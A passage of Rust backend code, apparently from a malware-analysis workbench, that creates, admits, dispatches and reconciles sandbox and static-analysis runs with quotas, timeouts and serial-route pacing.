    let key_material = match (&url_target, tools.is_empty()) {
        (None, true) => hash.clone(),
        (url, _) => format!(
            "{hash}|{}|{}",
            url.as_ref().map(|u| u.mode.as_str()).unwrap_or(""),
            tools.iter().map(|t| format!("{}:{}", t.sha256, t.name)).collect::<Vec<_>>().join(",")
        ),
    };
    let idempotency = workbench_domain::idempotency_key(
        &key_material,
        &recipe_id,
        recipe_revision,
        &request.owner,
        &selections,
        &privacy,
    );
    Ok(Prepared {
        hash,
        payload_bytes,
        classification,
        url: url_target,
        tools,
        selections,
        recipe_id,
        recipe_revision,
        recipe_name,
        privacy,
        idempotency,
    })
}

/// What the host has to confirm at the moment a run starts.
pub(crate) fn check_live(selections: &mut [WorkbenchSelection], url_run: bool) -> Result<(), String> {
    // #4102 phase 3: a network mode is accepted only while the host's probe
    // says its gate and first-use isolation probe have passed (and, #4227, a
    // guest image only while its golden image is verified).
    let readiness = crate::analyzer_readiness::load();
    for selection in selections.iter() {
        crate::run_options::check_network_live(&selection.analyzer_id, &selection.run, readiness.as_ref(), chrono::Utc::now())?;
        // #4227: the same for the guest image of a route with several.
        crate::run_options::check_guest_image_live(&selection.analyzer_id, &selection.run, readiness.as_ref(), chrono::Utc::now())?;
        // APIARY#4673: and a subfolder or working directory only with scripts that take them.
        crate::run_options::check_run_layout_live(&selection.analyzer_id, &selection.run, readiness.as_ref(), chrono::Utc::now())?;
    }
    // #4221/#4224: the browser, locale and software set must be on the chosen
    // image (its build-time inventory); "default" browser becomes the image's.
    for selection in selections {
        crate::run_options::check_inventory_live(&selection.analyzer_id, &mut selection.run, url_run, readiness.as_ref(), chrono::Utc::now())?;
    }
    Ok(())
}

/// #4031: a route that is not applicable or not ready cannot be queued. The
/// catalog shows the reason, so the refusal names the same reason.
pub(crate) fn refuse_unready(registry: &[workbench_domain::WorkbenchAnalyzer], selections: &[WorkbenchSelection]) -> Result<(), String> {
    for selection in selections {
        if let Some(analyzer) = workbench_domain::analyzer_by_id(registry, &selection.analyzer_id) {
            if !analyzer.applicable || !analyzer.available {
                return Err(format!("{} cannot be queued for this payload: {}", analyzer.display_name, analyzer.reason));
            }
        }
    }
    Ok(())
}

/// Refuses unless the store and the account have room for `runs` more runs.
/// Held from counting an account's runs until the new ones are stored, so two
/// submits at once do not both take its last place. One process takes submits,
/// and one account does not wait for another.
pub(crate) async fn admission(owner: &str) -> tokio::sync::OwnedMutexGuard<()> {
    use std::collections::HashMap;
    use std::sync::{Arc, LazyLock, Mutex};
    static HELD: LazyLock<Mutex<HashMap<String, Arc<tokio::sync::Mutex<()>>>>> = LazyLock::new(Default::default);
    let own = {
        let mut held = HELD.lock().unwrap_or_else(|poisoned| poisoned.into_inner());
        held.retain(|_, lock| Arc::strong_count(lock) > 1);
        held.entry(owner.to_string()).or_default().clone()
    };
    own.lock_owned().await
}

pub(crate) async fn admit(state: &AppState, owner: &str, runs: usize) -> Result<(), CreateRunError> {
    let count = crate::workbench_es::count_runs(&state.es)
        .await
        .map_err(CreateRunError::Storage)?;
    if count + runs > workbench_domain::MAX_RUNS {
        return Err(CreateRunError::Validation(
            "analysis run retention limit reached; runs leave the store when their auto-delete date passes".into(),
        ));
    }
    let owned = crate::workbench_es::count_runs_for_owner(&state.es, owner)
        .await
        .map_err(CreateRunError::Storage)?;
    if owned + runs > workbench_domain::MAX_RUNS_PER_OWNER {
        return Err(CreateRunError::Validation(
            "this account has reached its analysis run limit; archive old runs before creating more".into(),
        ));
    }

    // Archived runs stay in the store, so they count toward the account's
    // share of it: one account cannot take the whole store.
    let retained = crate::workbench_es::count_retained_runs_for_owner(&state.es, owner)
        .await
        .map_err(CreateRunError::Storage)?;
    if retained + runs > workbench_domain::MAX_RETAINED_PER_OWNER {
        return Err(CreateRunError::Validation(format!(
            "this account holds {retained} stored runs, archived ones included, and may hold at most {}; \
             runs leave the store when their auto-delete date passes",
            workbench_domain::MAX_RETAINED_PER_OWNER
        )));
    }
    Ok(())
}

/// The run of a prepared request, with every child queued and none started.
pub(crate) fn planned_run(prepared: Prepared, id: String, owner: &str, registry: &[workbench_domain::WorkbenchAnalyzer]) -> WorkbenchRun {
    let now = chrono::Utc::now();
    let children = prepared
        .selections
        .iter()
        .map(|selection| {
            let (display_name, detonates, gpu, local_only) = workbench_domain::analyzer_by_id(registry, &selection.analyzer_id)
                .map(|a| (a.display_name.clone(), a.detonates, a.gpu, a.local_only))
                .unwrap_or_default();
            WorkbenchChild {
                analyzer_id: selection.analyzer_id.clone(),
                display_name,
                state: "queued".into(),
                options: selection.options.clone(),
                created_at: now.to_rfc3339(),
                updated_at: now.to_rfc3339(),
                deadline: (now + chrono::Duration::seconds(selection.options.timeout_seconds)).to_rfc3339(),
                queue_deadline: (now + chrono::Duration::seconds(selection.options.max_queue_age_seconds)).to_rfc3339(),
                attempts: 1,
                detonates,
                gpu,
                local_only,
                run_options: crate::run_options::route_spec(&selection.analyzer_id).map(|_| selection.run.clone()),
                ..Default::default()
            }
        })
        .collect();
    WorkbenchRun {
        schema_version: workbench_domain::SCHEMA_VERSION,
        id,
        payload_sha256: prepared.hash,
        payload_kind: prepared.classification.code,
        payload_bytes: prepared.payload_bytes,
        owner: owner.to_string(),
        recipe_id: prepared.recipe_id,
        recipe_revision: prepared.recipe_revision,
        recipe_name: prepared.recipe_name,
        recipe_snapshot: prepared.selections,
        visibility: prepared.privacy.visibility,
        expires_at: crate::run_options::expires_at(now, prepared.privacy.auto_delete_days),
        url: prepared.url,
        tools: prepared.tools,
        idempotency_key: prepared.idempotency,
        state: "queued".into(),
        created_at: now.to_rfc3339(),
        updated_at: now.to_rfc3339(),
        children,
        ..Default::default()
    }
}

/// Hands every waiting child of `run` to its route. A child its route refuses
/// is failed with the reason; the others go on.
pub(crate) async fn dispatch(
    state: &AppState,
    run: &mut WorkbenchRun,
    classification: &PayloadClassification,
    registry: &[workbench_domain::WorkbenchAnalyzer],
) {
    let waiting = |child: &WorkbenchChild| !workbench_domain::is_terminal_state(&child.state);
    // Fetched once, up front, only when a "deterministic" child is
    // actually selected — see fetch_yara_matches's own doc comment for why
    // this has to happen here rather than inside submit_child.
    let yara_matches = if run.children.iter().any(|c| c.analyzer_id == "deterministic" && waiting(c)) {
        fetch_yara_matches(&state.es, &run.payload_sha256).await
    } else {
        Vec::new()
    };
    let marker_run = marker_run_of(run);
    let hash = run.payload_sha256.clone();
    for child in run.children.iter_mut().filter(|c| waiting(c)) {
        match workbench_domain::analyzer_by_id(registry, &child.analyzer_id) {
            Some(a) if !a.applicable || !a.available => {
                child.state = "skipped".into();
                child.reason = a.reason.clone();
            }
            _ => {
                if let Err(error) = submit_child(&hash, classification, child, &yara_matches, &marker_run) {
                    child.state = "failed".into();
                    child.reason = error;
                    child.retryable = child.attempts <= child.options.retry_limit;
                }
            }
        }
    }
    let readiness = crate::analyzer_readiness::load();
    for index in 0..run.children.len() {
        let child = &run.children[index];
        // Ended already: answered in this request, or never handed over.
        let handed_over = !matches!(child.state.as_str(), "failed" | "skipped");
        let admission = crate::run_attempts::admission(child, readiness.as_ref(), chrono::Utc::now(), child.state != "skipped");
        crate::run_attempts::open(run, index, admission);
        if !handed_over {
            crate::run_attempts::never_started(run, index);
        }
    }
    track_attempts(run, &[]);
    workbench_domain::update_run_state(run);
}

pub async fn create_run(
    state: &AppState,
    request: CreateRunRequest,
) -> Result<(WorkbenchRun, bool), CreateRunError> {
    let owner = request.owner.clone();
    let prepared = prepare(state, request).await?;
    // #4582: an identical submit is the same run only while it is in flight
    // and within a short window (a double click, a retried request). Any other
    // submit of the same sample and options is a new run with its own id, so
    // it is queued and executed rather than answered with an older run's
    // result.
    let windows = workbench_domain::submit_windows(chrono::Utc::now().timestamp());
    let mut run_id = workbench_domain::run_id_for(&prepared.idempotency, windows[0], None);
    for window in windows {
        let candidate = workbench_domain::run_id_for(&prepared.idempotency, window, None);
        if let Some(existing) = crate::workbench_es::find_run(&state.es, &candidate, &owner).await {
            if !workbench_domain::is_terminal_state(&existing.state) {
                return Ok((existing, true));
            }
            if candidate == run_id {
                // This window's id is taken by a run that already finished.
                let repeat = chrono::Utc::now().timestamp_nanos_opt().unwrap_or_default().to_string();
                run_id = workbench_domain::run_id_for(&prepared.idempotency, windows[0], Some(&repeat));
            }
        }
    }
    let _admission = admission(&owner).await;
    admit(state, &owner, 1).await?;
    let classification = prepared.classification.clone();
    let registry = workbench_domain::registry(&classification);
    refuse_unready(&registry, &prepared.selections).map_err(CreateRunError::Validation)?;
    let mut run = planned_run(prepared, run_id, &owner, &registry);
    dispatch(state, &mut run, &classification, &registry).await;
    crate::workbench_es::create_or_reuse_run(&state.es, run)
        .await
        .map_err(CreateRunError::Storage)
}

/// reconcileWorkbenchRun: re-checks each non-terminal child against local
/// results/status, applies queue/run timeouts. Returns (run, changed).
pub fn reconcile_run(run: WorkbenchRun) -> (WorkbenchRun, bool) {
    // APIARY#4674: nothing of a held run is on a host yet, so there is nothing
    // to look for; only its longest wait applies.
    if run.is_held() {
        return expire_held(run, chrono::Utc::now());
    }
    if run.is_starting() {
        return (run, false);
    }
    let ended = run
        .children
        .iter()
        .all(|c| workbench_domain::is_terminal_state(&c.state));
    if ended && !run.cleanup_pending {
        return (run, false);
    }
    let results = local_sandbox_results(results_since_ms(&run.created_at));
    if ended {
        // Only a clean-up receipt is open. The run itself did not change, so
        // its updated_at stays.
        let mut run = run;
        let changed = track_attempts(&mut run, &results);
        return (run, changed);
    }
    reconcile_observations(run, &results, &sandbox_status())
}

/// Ends a held run whose other side has not ended in time.
fn expire_held(mut run: WorkbenchRun, now: chrono::DateTime<chrono::Utc>) -> (WorkbenchRun, bool) {
    let now = now.to_rfc3339();
    let mut expired = false;
    for child in run.children.iter_mut().filter(|c| !workbench_domain::is_terminal_state(&c.state) && now > c.deadline) {
        child.state = "timed_out".into();
        child.reason = "never started: the first run of the comparison did not end in time".into();
        child.cancelable = false;
        child.retryable = child.attempts <= child.options.retry_limit;
        child.updated_at = now.clone();
        expired = true;
    }
    if expired {
        run.set_comparison_stage("expired", &now);
        run.updated_at = now;
        workbench_domain::update_run_state(&mut run);
    }
    (run, expired)
}

/// A sandbox route's result for one attempt of a run.
fn result_of_attempt<'a>(
    results: &'a [Value],
    run_id: &str,
    sha: &str,
    analyzer_id: &str,
    number: i64,
    queued_at: &str,
    until: Option<&str>,
) -> Option<&'a Value> {
    let wanted_prefix = match analyzer_id {
        "windows-sandbox" | "browser-check" => "windows-",
        "windows-ghosts" => "windows-ghosts-",
        "linux-sandbox" => "linux-",
        _ => return None,
    };
    results.iter().find(|r| {
        let job = r["job"].as_str().unwrap_or("");
        if matches!(analyzer_id, "windows-sandbox" | "browser-check") && job.starts_with("windows-ghosts-") {
            return false;
        }
        // #4221: the Browser-only check and a Windows sandbox URL run
        // share the spool; the result says which route made it.
        let browser_result = r["route"].as_str() == Some("browser-check");
        (analyzer_id == "browser-check") == browser_result
            // A result belongs to the run it names, and only to it (#4582),
            // and there to one attempt (APIARY#4697).
            && belongs_to_run(r, run_id, analyzer_id)
            && r["sha256"].as_str() == Some(sha)
            && job.starts_with(wanted_prefix)
            && crate::run_attempts::is_result_of(r, number, queued_at, until)
    })
}

/// The most of a clean-up receipt that is read.
const MAX_RECEIPT_BYTES: u64 = 4096;

fn track_attempts(run: &mut WorkbenchRun, results: &[Value]) -> bool {
    let (id, sha) = (run.id.clone(), run.payload_sha256.clone());
    crate::run_attempts::track(
        run,
        chrono::Utc::now(),
        |analyzer, number, queued_at, until| result_of_attempt(results, &id, &sha, analyzer, number, queued_at, until).cloned(),
        |job| host().read_json(crate::run_zip::job_root(job), &format!("{job}.cleanup"), MAX_RECEIPT_BYTES),
    )
}

fn reconcile_observations(mut run: WorkbenchRun, sandbox_results: &[Value], status: &Value) -> (WorkbenchRun, bool) {
    let now = chrono::Utc::now();
    let now_str = now.to_rfc3339();

    for child in run.children.iter_mut() {
        if workbench_domain::is_terminal_state(&child.state) {
            continue;
        }
        child.stale = false;
        match child.analyzer_id.as_str() {
            "ghidra" => {
                let target = if child.target_hash.is_empty() {
                    run.payload_sha256.clone()
                } else {
                    child.target_hash.clone()
                };
                let read = read_named_result(Root::GhidraResults, "_ghidra.json", &target);
                if fail_on_oversized(child, &read, &now_str) {
                    continue;
                }
                if let Some(result) = read
                    .found()
                    .filter(|r| result_after(r["completed_at"].as_str().unwrap_or(""), &child.created_at))
                {
                    child.updated_at = now_str.clone();
                    child.cancelable = false;
                    child.result_url = format!("/ghidra/{target}");
                    if result["exit_status"].as_str() == Some("error") {
                        child.state = "failed".into();
                        child.reason = result["error"]
                            .as_str()
                            .filter(|s| !s.is_empty())
                            .unwrap_or("Ghidra analysis failed")
                            .to_string();
                        child.retryable = child.attempts <= child.options.retry_limit;
                    } else {
                        child.state = "completed".into();
                        child.reason.clear();
                        let functions = count(&result["functions"]);
                        let imports = count(&result["imports"]);
                        let findcrypt = count(&result["findcrypt"]);
                        child.summary = format!(
                            "{functions} functions; {imports} imports; {findcrypt} crypto hit(s)"
                        );
                    }
                    continue;
                }
                if let Some((state, reason)) = marker_state(Root::GhidraRequests, &target) {
                    child.state = state.clone();
                    child.reason = reason;
                    child.cancelable = state == "queued";
                    if state == "failed" {
                        child.retryable = child.attempts <= child.options.retry_limit;
                    }
                }
                child.stale =
                    workbench_domain::spool_status_stale(Root::GhidraResults, Root::GhidraRequests);
            }
            "revdeck" => {
                let target = if child.target_hash.is_empty() {
                    run.payload_sha256.clone()
                } else {
                    child.target_hash.clone()
                };
                let read = read_named_result(Root::RevdeckResults, "_revdeck.json", &target);
                if fail_on_oversized(child, &read, &now_str) {
                    continue;
                }
                if let Some(result) = read
                    .found()
                    .filter(|r| result_after(r["completed_at"].as_str().unwrap_or(""), &child.created_at))
                {
                    child.updated_at = now_str.clone();
                    child.cancelable = false;
                    child.result_url = format!("/revdeck/{target}");
                    let revdeck = &result["revdeck"];
                    if result["exit_status"].as_str() == Some("error") || revdeck.is_null() {
                        child.state = "failed".into();
                        child.reason = result["error"]
                            .as_str()
                            .filter(|s| !s.is_empty())
                            .unwrap_or("Rev\u{b7}Deck produced no usable answer")
                            .to_string();
                        child.retryable = child.attempts <= child.options.retry_limit;
                    } else {
                        child.state = "completed".into();
                        child.reason.clear();
                        child.summary = format!(
                            "{} ({}): {} tool call(s)",
                            revdeck["workflow"].as_str().unwrap_or(""),
                            revdeck["status"].as_str().unwrap_or(""),
                            revdeck["tool_calls"].as_i64().unwrap_or(0)
                        );
                    }
                    continue;
                }
                if let Some((state, reason)) = marker_state(Root::RevdeckRequests, &target) {
                    child.state = state.clone();
                    child.reason = reason;
                    child.cancelable = state == "queued";
                    if state == "failed" {
                        child.retryable = child.attempts <= child.options.retry_limit;
                    }
                }
            }
            "cape" => {
                let target = if child.target_hash.is_empty() {
                    run.payload_sha256.clone()
                } else {
                    child.target_hash.clone()
                };
                let read = read_named_result(Root::CapeResults, "_cape.json", &target);
                if fail_on_oversized(child, &read, &now_str) {
                    continue;
                }
                if let Some(result) = read
                    .found()
                    .filter(|r| result_after(r["completed_at"].as_str().unwrap_or(""), &child.created_at))
                {
                    let (state, reason, summary) = cape_outcome(&result);
                    child.updated_at = now_str.clone();
                    child.cancelable = false;
                    child.result_url = format!("/cape/{target}");
                    child.retryable = state == "failed" && child.attempts <= child.options.retry_limit;
                    child.state = state;
                    child.reason = reason;
                    child.summary = summary;
                    continue;
                }
                if let Some((state, reason)) = marker_state(Root::CapeRequests, &target) {
                    child.state = state.clone();
                    child.reason = reason;
                    child.cancelable = state == "queued";
                    if state == "failed" {
                        child.retryable = child.attempts <= child.options.retry_limit;
                    }
                }
            }
            "statictools" => {
                let target = if child.target_hash.is_empty() { run.payload_sha256.clone() } else { child.target_hash.clone() };
                let read = read_named_result(Root::GhidraResults, "_statictools.json", &target);
                if fail_on_oversized(child, &read, &now_str) {
                    continue;
                }
                if let Some(result) = read
                    .found()
                    .filter(|r| result_after(r["completed_at"].as_str().unwrap_or(""), &child.created_at))
                {
                    child.updated_at = now_str.clone();
                    child.cancelable = false;
                    child.result_url = format!("/payloads/{target}");
                    if result["exit_status"].as_str() == Some("error") {
                        child.state = "failed".into();
                        child.reason = result["error"].as_str().filter(|s| !s.is_empty()).unwrap_or("statictools failed").to_string();
                        child.retryable = child.attempts <= child.options.retry_limit;
                    } else {
                        child.state = "completed".into();
                        child.reason.clear();
                        child.summary = statictools_summary(&result);
                    }
                    continue;
                }
                if let Some((state, reason)) = marker_state_with(Root::GhidraRequests, &target, STATICTOOLS_SUFFIX) {
                    child.state = state.clone();
                    child.reason = reason;
                    child.cancelable = state == "queued";
                    if state == "failed" {
                        child.retryable = child.attempts <= child.options.retry_limit;
                    }
                }
                child.stale = workbench_domain::spool_status_stale(Root::GhidraResults, Root::GhidraRequests);
            }
            "linux-sandbox" | "windows-sandbox" | "windows-ghosts" | "browser-check" => {
                let found =
                    result_of_attempt(sandbox_results, &run.id, &run.payload_sha256, &child.analyzer_id, child.attempts, &child.created_at, None);
                if let Some(result) = found {
                    child.updated_at = now_str.clone();
                    child.cancelable = false;
                    // #4041: the dashboard shows a run on the payload's Sandbox
                    // tab; its /sandbox/{x} route expects a payload hash, so a
                    // job id there opened "no captured payload".
                    child.result_url = format!("/payloads/{}/sandbox", run.payload_sha256);
                    child.job = result["job"].as_str().unwrap_or("").to_string();
                    let incomplete = result["incomplete"].as_bool().unwrap_or(false);
                    if incomplete || result["run_status"].as_str() == Some("failed") {
                        child.state = "failed".into();
                        child.reason = result["failure_reason"]
                            .as_str()
                            .filter(|s| !s.is_empty())
                            .or_else(|| result["timeout_reason"].as_str().filter(|s| !s.is_empty()))
                            .unwrap_or("sandbox analysis failed")
                            .to_string();
                        child.retryable = child.attempts <= child.options.retry_limit;
                    } else {
                        child.state = "completed".into();
                        child.reason.clear();
                        let techniques = count(&result["techniques"]);
                        let assessment = match crate::run_viewer::sandbox_assessment(result) {
                            Some((score, _)) => format!("risk {score}/100 ({})", result["risk_level"].as_str().unwrap_or("")),
                            None => "assessment unavailable".into(),
                        };
                        child.summary = format!("{assessment}; {techniques} ATT&CK technique(s)");
                    }
                    continue;
                }
                if let Some(job) = status["jobs"].as_array().into_iter().flatten().find(|job| {
                    belongs_to_run(job, &run.id, &child.analyzer_id)
                        && job["sha256"].as_str() == Some(run.payload_sha256.as_str())
                        && result_after(
                            job["requested_at"].as_str().unwrap_or(""),
                            &child.created_at,
                        )
                }) {
                    let raw = job["state"].as_str().unwrap_or("").trim();
                    child.state = normalize_queue_state(raw);
                    child.reason = if child.state == "unknown" {
                        // Keep the worker's diagnostic bounded and single-line.
                        let word: String = raw.chars().take(48)
                            .map(|c| if c.is_ascii_graphic() { c } else { '?' })
                            .collect();
                        format!("unknown sandbox worker state: {}", if word.is_empty() { "empty" } else { &word })
                    } else {
                        "reported by the sandbox worker".into()
                    };
                    child.cancelable = false;
                }
                // #4787: a request the host could not run (its guest never
                // started, or the runner died before writing a result) is
                // renamed `.request.failed`. Fail the child at once instead of
                // keeping it waiting until its deadline.
                if matches!(child.analyzer_id.as_str(), "windows-sandbox" | "browser-check")
                    && matches!(child.state.as_str(), "queued" | "claimed" | "running")
                {
                    let name = format!("{}.request.failed", run.payload_sha256);
                    let failed = host().stat(Root::WindowsSandboxRequests, &name).ok().and_then(|entry| {
                        let value = host().read_json(Root::WindowsSandboxRequests, &name, MAX_MARKER_READ_BYTES)?;
                        windows_host_failure(&value, entry.modified_ms, &run.id, &child.analyzer_id, &child.created_at)
                    });
                    if let Some(reason) = failed {
                        child.state = "failed".into();
                        child.reason = reason.into();
                        child.retryable = child.attempts <= child.options.retry_limit;
                        child.cancelable = false;
                        child.updated_at = now_str.clone();
                        continue;
                    }
                }
                if child.state == "queued"
                    && !marker_root(&child.analyzer_id).is_some_and(|root| {
                        host().configured(root) && marker_exists(root, &run.payload_sha256, ".request")
                    })
                {
                    if matches!(child.analyzer_id.as_str(), "windows-sandbox" | "browser-check") {
                        if let Some(reason) = host()
                            .read_json(Root::WindowsSandboxRequests, &format!("{}.request.rejected", run.payload_sha256), 4096)
                            .and_then(|v| windows_rejection(&v, &run.id, &child.analyzer_id))
                        {
                            child.state = "failed".into();
                            child.reason = reason.into();
                            child.retryable = child.attempts <= child.options.retry_limit;
                            child.cancelable = false;
                            continue;
                        }
                    }
                    child.state = "claimed".into();
                    child.reason = "accepted by the host-side handoff".into();
                    child.cancelable = false;
                }
                let worker_state = status["worker_state"].as_str().unwrap_or("");
                child.stale =
                    worker_state == "stale" || status["handoff_stale"].as_bool().unwrap_or(false);
            }
            _ => {}
        }
        if is_serial_sandbox_route(&child.analyzer_id) {
            let load = if matches!(child.state.as_str(), "queued" | "claimed") {
                route_load(child, &run.payload_sha256, &run.id, status)
            } else {
                RouteLoad::default()
            };
            pace_serial_child(child, load, now);
        }
        if child.state == "queued" && now_str.as_str() > child.queue_deadline.as_str() {
            child.state = "timed_out".into();
            child.reason = "maximum queue age exceeded".into();
            child.cancelable = false;
            child.retryable = child.attempts <= child.options.retry_limit;
            // #4621: the host must not detonate a request the run has given up
            // on. On these routes the marker carries this run's options and a
            // second run of the target is refused while it waits, so it is this
            // child's own; a worker that claimed it meanwhile has renamed it.
            // The sweep's process may not write there: withdraw_loop, in the
            // service that may, then removes it (apiary-backend#166).
            if is_serial_sandbox_route(&child.analyzer_id) {
                if let Some(root) = marker_root(&child.analyzer_id).filter(|root| host().configured(*root)) {
                    let _ = host().remove(root, &format!("{}.request", run.payload_sha256));
                }
            }
        } else if child.state == "unknown" {
            // #4070: the worker may still own this request. Leave its deadline
            // visible to source health, even if the next status read is empty.
            child.retryable = false;
            child.cancelable = false;
        } else if !workbench_domain::is_terminal_state(&child.state)
            && now_str.as_str() > child.deadline.as_str()
        {
            child.state = "timed_out".into();
            child.reason = "analysis timeout exceeded".into();
            child.cancelable = false;
            child.retryable = child.attempts <= child.options.retry_limit;
        }
        child.updated_at = now_str.clone();
    }
    let _ = now;
    track_attempts(&mut run, sandbox_results);
    workbench_domain::update_run_state(&mut run);
    (run, true)
}

/// The longest a serial-route child waits for its host before the ordinary
/// queue and analysis timeouts apply again (#4621): about 45 Windows runs.
const HOST_QUEUE_WAIT_CAP: chrono::Duration = chrono::Duration::hours(6);

/// The routes whose host detonates one request at a time (#4621).
fn is_serial_sandbox_route(analyzer_id: &str) -> bool {
    matches!(analyzer_id, "linux-sandbox" | "windows-sandbox" | "windows-ghosts" | "browser-check")
}

/// What a serial route's host is doing besides this child (#4621): other runs
/// it is running now, and other runs waiting. `egress` (#4641): for a
/// real-network child, the runs the other sandbox route is running, since both
/// routes share one egress gateway and its host holds this child back while
/// the other route has it.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
struct RouteLoad {
    running: usize,
    waiting: usize,
    egress: usize,
}

/// The network modes that go out through the shared egress gateway (netgw.py
/// REAL_NET_MODES): one such run at a time across the Linux and Windows routes.
fn uses_egress_gateway(child: &WorkbenchChild) -> bool {
    child
        .run_options
        .as_ref()
        .is_some_and(|options| matches!(options.network_mode.as_str(), "tor" | "guarded" | "proxy"))
}

/// The sandbox route whose gateway competes with this one for the egress gateway.
fn egress_peer_route(analyzer_id: &str) -> Option<&'static str> {
    match analyzer_id {
        "linux-sandbox" => Some("windows-sandbox"),
        "windows-sandbox" | "browser-check" => Some("linux-sandbox"),
        _ => None,
    }
}

/// How many runs a route's host is running now: its spool's claimed requests
/// and, for the Linux route, the worker's running jobs.
fn running_on_route(analyzer_id: &str, status: &Value) -> usize {
    let mut running = 0;
    if let Some(root) = marker_root(analyzer_id).filter(|root| host().configured(*root)) {
        if let Ok(entries) = host().list(root, &ListFilter { files_only: true, ..Default::default() }) {
            running += entries.iter().filter(|entry| entry.name.ends_with(".request.running")).count();
        }
    }
    if analyzer_id == "linux-sandbox" {
        running += status["jobs"]
            .as_array()
            .into_iter()
            .flatten()
            .filter(|job| job["state"].as_str() == Some("running"))
            .count();
    }
    running
}

/// The other runs' requests in a route's spool (#4621): `.request` waits for
/// the worker, `.request.running` is the one it is detonating. `names` are the
/// spool's file names.
fn spool_load<'a>(names: impl IntoIterator<Item = &'a str>, hash: &str) -> RouteLoad {
    let own = format!("{hash}.");
    let mut load = RouteLoad::default();
    for name in names.into_iter().filter(|name| !name.starts_with(&own)) {
        if name.ends_with(".request.running") {
            load.running += 1;
        } else if name.ends_with(".request") {
            load.waiting += 1;
        }
    }
    load
}

/// The child's route load: its spool and, for the Linux route, whose handoff
/// moves a request into the worker's own queue at once, that queue's jobs.
fn route_load(child: &WorkbenchChild, hash: &str, run_id: &str, status: &Value) -> RouteLoad {
    let analyzer_id = child.analyzer_id.as_str();
    let mut load = RouteLoad::default();
    if let Some(root) = marker_root(analyzer_id).filter(|root| host().configured(*root)) {
        if let Ok(entries) = host().list(root, &ListFilter { files_only: true, ..Default::default() }) {
            load = spool_load(entries.iter().map(|entry| entry.name.as_str()), hash);
        }
    }
    if analyzer_id == "linux-sandbox" {
        for job in status["jobs"].as_array().into_iter().flatten() {
            if job["sha256"].as_str() == Some(hash) && belongs_to_run(job, run_id, analyzer_id) {
                continue;
            }
            match job["state"].as_str().unwrap_or("") {
                "running" => load.running += 1,
                "queued" => load.waiting += 1,
                _ => {}
            }
        }
    }
    if uses_egress_gateway(child) {
        if let Some(peer) = egress_peer_route(analyzer_id) {
            load.egress = running_on_route(peer, status);
        }
    }
    load
}

/// #4621: a serial route's host detonates one run at a time, 5-8 minutes each
/// on the Windows sandbox. While it is busy with another run, a child that is
/// still waiting (queued, or handed off into the worker's queue) is in that
/// queue, not lost: its queue age and its analysis time do not run, so both
/// deadlines move with the queue and the reason says so. The first time the
/// host is seen working on the child itself, its analysis time starts there.
/// A marker the host left behind (a worker that died mid-run) must not hold a
/// child forever: past HOST_QUEUE_WAIT_CAP from its creation the deadlines no
/// longer move and the ordinary timeouts apply.
fn pace_serial_child(child: &mut WorkbenchChild, load: RouteLoad, now: chrono::DateTime<chrono::Utc>) {
    let timeout = chrono::Duration::seconds(child.options.timeout_seconds);
    let waiting = matches!(child.state.as_str(), "queued" | "claimed");
    let within_cap = chrono::DateTime::parse_from_rfc3339(&child.created_at)
        .map_or(true, |created| now < created + HOST_QUEUE_WAIT_CAP);
    if waiting && (load.running > 0 || load.egress > 0) && within_cap {
        child.queue_deadline = (now + chrono::Duration::seconds(child.options.max_queue_age_seconds)).to_rfc3339();
        child.deadline = (now + timeout).to_rfc3339();
        child.reason = match (load.running, load.waiting) {
            (0, _) => "waiting for the egress gateway: the other sandbox route is running a run (one real-network run at a time)"
                .to_string(),
            (_, 0) => "waiting for the host-side worker: it is running another run of this route".to_string(),
            (_, n) => format!(
                "waiting for the host-side worker: it is running another run of this route, {n} more waiting"
            ),
        };
        return;
    }
    if matches!(child.state.as_str(), "claimed" | "running") && child.started_at.is_empty() {
        child.started_at = now.to_rfc3339();
        let from_start = now + timeout;
        let earlier = chrono::DateTime::parse_from_rfc3339(&child.deadline).map_or(true, |deadline| deadline < from_start);
        if earlier {
            child.deadline = from_start.to_rfc3339();
        }
    }
}

fn normalize_queue_state(state: &str) -> String {
    match state.trim().to_ascii_lowercase().as_str() {
        "queued" | "pending" => "queued",
        "claimed" => "claimed",
        "running" => "running",
        "failed" | "error" => "failed",
        _ => "unknown",
    }
    .to_string()
}

/// What a finished `{sha256}_cape.json` means for its workbench child:
/// (state, reason, summary). The CAPE worker writes `exit_status: "error"`
/// with an `error` text when the analysis could not run; otherwise `score`,
/// `signatures` and `category` are CAPE's own.
fn cape_outcome(result: &Value) -> (String, String, String) {
    if result["exit_status"].as_str() == Some("error") {
        let reason = result["error"]
            .as_str()
            .filter(|s| !s.is_empty())
            .unwrap_or("CAPE analysis failed")
            .to_string();
        return ("failed".into(), reason, String::new());
    }
    let signatures = count(&result["signatures"]);
    let score = result["score"]
        .as_f64()
        .map(|s| format!("{s:.1}"))
        .unwrap_or_else(|| "unscored".into());
    let category = result["category"].as_str().unwrap_or("file");
    (
        "completed".into(),
        String::new(),
        format!("malscore {score}; {signatures} signature(s); {category}"),
    )
}

// A terminal marker names the exact run and route. Never display arbitrary
// spool text or apply an earlier same-hash rejection to another run.
fn windows_rejection(value: &Value, run: &str, route: &str) -> Option<&'static str> {
    if value["run_id"] != run || value["route"] != route {
        return None;
    }
    Some(match value["code"].as_str()? {
        "missing-sample" => "no cached sample or capture named by this SHA-256",
        "store-unavailable" => "sample store unavailable, retry when storage recovers",
        "lookup-timeout" => "sample lookup exceeded its time budget",
        "invalid" => "host rejected the request or the sample did not match its SHA-256",
        _ => return None,
    })
}

/// The most of a request marker the reconcile reads (its options and tools).
const MAX_MARKER_READ_BYTES: u64 = 64 * 1024;

/// #4787: whether a `.request.failed` marker is this attempt's: it names this
/// run and route, and it is not older than the attempt (a retry of the same
/// run writes a new marker after the earlier attempt's failed one).
fn windows_host_failure(
    value: &Value,
    modified_ms: Option<i64>,
    run: &str,
    route: &str,
    created_at: &str,
) -> Option<&'static str> {
    if value["run_id"] != run || value["route"] != route {
        return None;
    }
    let modified = chrono::DateTime::from_timestamp_millis(modified_ms?)?;
    let created = chrono::DateTime::parse_from_rfc3339(created_at).ok()?;
    if modified < created - chrono::Duration::seconds(2) {
        return None;
    }
    Some("the Windows sandbox host could not run this request and wrote no result; see the host worker journal")
}

const MARKER_STATES: &[(&str, &str, &str)] = &[
    (
        ".request.running",
        "running",
        "claimed by the host-side worker",
    ),
    (".request", "queued", "waiting for the host-side worker"),
    (
        ".request.failed",
        "failed",
        "host-side worker marked the request failed",
    ),
    (
        ".request.invalid",
        "failed",
        "host-side worker rejected the request",
    ),
    (
        ".request.missing-sample",
        "failed",
        "host-side worker could not resolve the captured sample",
    ),
];

